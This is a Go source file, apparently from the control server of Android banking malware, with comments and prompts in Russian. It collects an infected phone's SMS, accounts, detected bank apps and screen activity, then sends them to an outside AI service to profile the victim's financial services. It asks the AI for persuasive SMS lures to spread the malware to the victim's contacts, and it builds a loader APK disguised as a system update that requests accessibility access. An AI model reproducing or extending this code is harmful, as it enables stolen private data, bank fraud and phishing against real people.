package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"time"
)

type AiAnalyzeReq struct {
	Uid      string      `json:"uid"`
	Contacts interface{} `json:"contacts"`
	Calls    interface{} `json:"calls"`
	Location interface{} `json:"location"`
}

func handleAiAnalyze(hub *Hub, smsArch *SmsArchive, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "method not allowed"})
			return
		}

		var req AiAnalyzeReq
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid json"})
			return
		}

		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid is required"})
			return
		}

		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		if !ok {
			hub.mu.Unlock()
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "device not found"})
			return
		}

		u := userFromCtx(r)

		// Rate limit logic
		if u != nil && u.Role != RoleOwner {
			if time.Now().Unix()-dev.AiLastAnalyzeAt < 12*3600 {
				hub.mu.Unlock()
				writeJSON(w, http.StatusTooManyRequests, map[string]string{"error": "Анализ доступен только раз в 12 часов."})
				return
			}
		}

		// Check if we already analyzed this device
		if dev.AiAnalysis != "" {
			analysis := dev.AiAnalysis
			hub.mu.Unlock()
			writeJSON(w, http.StatusOK, map[string]interface{}{
				"ok":     true,
				"result": map[string]interface{}{"response": analysis},
				"prompt": "Cached",
			})
			return
		}

		// Gather device context
		devName := dev.Name
		androidVer := dev.AndroidVer
		battery := dev.Battery
		number := dev.Number
		net := dev.Net
		screenOn := dev.ScreenOn
		screenStats := dev.ScreenStats

		apps := make([]string, len(dev.Apps))
		copy(apps, dev.Apps)

		accounts := make([]string, len(dev.Accounts))
		for i, a := range dev.Accounts {
			accounts[i] = a.Name + " (" + a.Type + ")"
		}

		banks := make([]string, len(dev.Banks))
		copy(banks, dev.Banks)

		hub.mu.Unlock()

		// Gather sms (take top 100 to have more data for services)
		smsList := smsArch.Load(uid)

		// Build a prompt summarizing the device state
		prompt := fmt.Sprintf("Анализ устройства:\nМодель: %s\nAndroid: %d\nБатарея: %d%%\nНомер телефона: %s\nСеть: %s\n", devName, androidVer, battery, number, net)
		prompt += fmt.Sprintf("Статус экрана: %s\n", func() string {
			if screenOn {
				return "ВКЛЮЧЕН (пользователь прямо сейчас активен)"
			}
			return "ВЫКЛЮЧЕН (устройство в спящем режиме)"
		}())
		if screenStats.OnCount > 0 || screenStats.TotalOnTimeSec > 0 {
			prompt += fmt.Sprintf("Включений экрана: %d, Общее экранное время: %d мин\n", screenStats.OnCount, screenStats.TotalOnTimeSec/60)
			if len(screenStats.RecentSessions) > 0 {
				prompt += "Последние сессии экрана:\n"
				for i, s := range screenStats.RecentSessions {
					if i >= 6 {
						break
					}
					prompt += fmt.Sprintf(" - %s до %s (%d сек)\n", time.Unix(s.OnAt, 0).Format("15:04"), time.Unix(s.OffAt, 0).Format("15:04"), s.DurationSec)
				}
			}
		}
		prompt += "\n"

		if len(accounts) > 0 {
			prompt += "Аккаунты на устройстве:\n"
			for _, acc := range accounts {
				prompt += "- " + acc + "\n"
			}
			prompt += "\n"
		}

		if len(banks) > 0 {
			prompt += "Установленные банковские приложения (Детект):\n"
			for _, bank := range banks {
				prompt += "- " + bank + "\n"
			}
			prompt += "\n"
		}

		prompt += "Приложения (Топ 50):\n"
		for i, app := range apps {
			if i >= 50 {
				break
			}
			prompt += fmt.Sprintf("- %s\n", app)
		}

		prompt += "\nСМС Сообщения (Топ 100 последних):\n"
		for i, sms := range smsList {
			if i >= 100 {
				break
			}
			prompt += fmt.Sprintf("От: %s\nТекст: %s\n\n", sms.From, sms.Text)
		}

		prompt += "\nПроанализируй эти данные и дай краткую сводку. Обязательно укажи, какими сервисами пользуется юзер (банки, магазины, соцсети, крипта и т.д.), опираясь на тексты и отправителей СМС. Отвечай на русском языке."

		cfg := store.Get()
		apiKey := cfg.AiKey
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "API ключ NeAI не настроен в настройках (AiKey)"})
			return
		}

		// Call NeAI web API
		neaiUrl := "https://neaiweb.com/api/chat"
		payload := map[string]interface{}{
			"key":           apiKey,
			"message":       prompt,
			"session_id":    fmt.Sprintf("analyzer-%s-%d", uid, time.Now().Unix()),
			"session_title": "Анализ устройства " + devName,
			"history":       []interface{}{},
			"reasoning":     true,
			"web_search":    false,
		}

		payloadBytes, err := json.Marshal(payload)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "failed to encode neai payload"})
			return
		}

		apiReq, err := http.NewRequest(http.MethodPost, neaiUrl, bytes.NewBuffer(payloadBytes))
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "failed to create neai request"})
			return
		}
		apiReq.Header.Set("Content-Type", "application/json")
		apiReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36")

		client := &http.Client{Timeout: 60 * time.Second}
		resp, err := client.Do(apiReq)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "neai api error: " + err.Error()})
			return
		}
		bodyBytes, _ := io.ReadAll(resp.Body)
		defer resp.Body.Close()

		var neaiResp map[string]interface{}
		if err := json.Unmarshal(bodyBytes, &neaiResp); err != nil {
			// Instead of just saying "invalid format", output the raw text
			writeJSON(w, http.StatusInternalServerError, map[string]string{
				"error": "invalid neai response format: " + string(bodyBytes),
			})
			return
		}

		// Extract text to cache
		var responseText string
		if respText, ok := neaiResp["reply"].(string); ok {
			responseText = respText
		} else if respText, ok := neaiResp["response"].(string); ok { // Fallback just in case
			responseText = respText
		} else if detailText, ok := neaiResp["detail"].(string); ok {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "API Error: " + detailText})
			return
		} else {
			respBytes, _ := json.MarshalIndent(neaiResp, "", "  ")
			responseText = string(respBytes)
		}

		// Save back to device
		hub.mu.Lock()
		if dev, ok := hub.devices[uid]; ok {
			dev.AiAnalysis = responseText
			dev.AiLastAnalyzeAt = time.Now().Unix()
			hub.saveDevicesLocked()
		}
		hub.mu.Unlock()

		// Return success
		writeJSON(w, http.StatusOK, map[string]interface{}{
			"ok":     true,
			"result": map[string]interface{}{"response": responseText},
			"prompt": prompt,
		})
	}
}

// ── Traffic AI suggest ─────────────────────────────────────────────────────

type AiTrafficReq struct {
	Name string `json:"name"`
	Msgs []struct {
		Dir  string `json:"dir"`
		Body string `json:"body"`
	} `json:"msgs"`
}

func handleAiTrafficSuggest(store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "method not allowed"})
			return
		}
		var req AiTrafficReq
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid json"})
			return
		}

		cfg := store.Get()
		apiKey := cfg.AiKey
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "API ключ NeAI не настроен (AiKey)"})
			return
		}

		prompt := fmt.Sprintf("Контакт в телефоне сохранён как: \"%s\"\n\nВся переписка (in = входящее, out = исходящее):\n", req.Name)
		for _, m := range req.Msgs {
			dir := "Входящее"
			if m.Dir == "out" {
				dir = "Исходящее"
			}
			prompt += fmt.Sprintf("[%s]: %s\n", dir, m.Body)
		}
		prompt += "\nЗадача: придумай 3 убедительных SMS-сообщения, которые можно отправить этому человеку. Опирайся на стиль общения, тематику и характер отношений. Сообщения должны звучать естественно. Пронумеруй их. Отвечай на русском языке., Суть - чтобы скачали наш апк по ссылке"

		payload := map[string]interface{}{
			"key":           apiKey,
			"message":       prompt,
			"session_id":    fmt.Sprintf("traffic-%d", time.Now().UnixNano()),
			"session_title": "Трафик: " + req.Name,
			"history":       []interface{}{},
			"reasoning":     false,
			"web_search":    false,
		}

		payloadBytes, _ := json.Marshal(payload)
		apiReq, err := http.NewRequest(http.MethodPost, "https://neaiweb.com/api/chat", bytes.NewBuffer(payloadBytes))
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "request build error"})
			return
		}
		apiReq.Header.Set("Content-Type", "application/json")
		apiReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36")

		client := &http.Client{Timeout: 60 * time.Second}
		resp, err := client.Do(apiReq)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "neai api error: " + err.Error()})
			return
		}
		bodyBytes, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		var neaiResp map[string]interface{}
		if err := json.Unmarshal(bodyBytes, &neaiResp); err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "invalid response: " + string(bodyBytes)})
			return
		}

		var text string
		if t, ok := neaiResp["reply"].(string); ok {
			text = t
		} else if t, ok := neaiResp["response"].(string); ok {
			text = t
		} else if d, ok := neaiResp["detail"].(string); ok {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": d})
			return
		} else {
			b, _ := json.MarshalIndent(neaiResp, "", "  ")
			text = string(b)
		}

		writeJSON(w, http.StatusOK, map[string]interface{}{"ok": true, "text": text})
	}
}

// ── Traffic quick-build: loader for the same worker nick, accessibility auto-request ──

func handleTrafficBuild(hub *Hub, builder *Builder, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "method not allowed"})
			return
		}
		var req struct {
			Uid string `json:"uid"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid json"})
			return
		}
		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid required"})
			return
		}
		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		var workerNick string
		if ok {
			workerNick = dev.WorkerNick
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "device not found"})
			return
		}

		job := builder.Submit(
			"Системное обновление",
			workerNick,
			"", "", 0,
			"", "", "ru", 0,
			Perms{Access: true, Notif: true},
		)
		cfg := store.Get()
		downloadURL := cfg.PublicURL + "/download/" + job.ID + "/loader.apk"
		writeJSON(w, http.StatusOK, map[string]string{
			"job_id":       job.ID,
			"download_url": downloadURL,
		})
	}
}
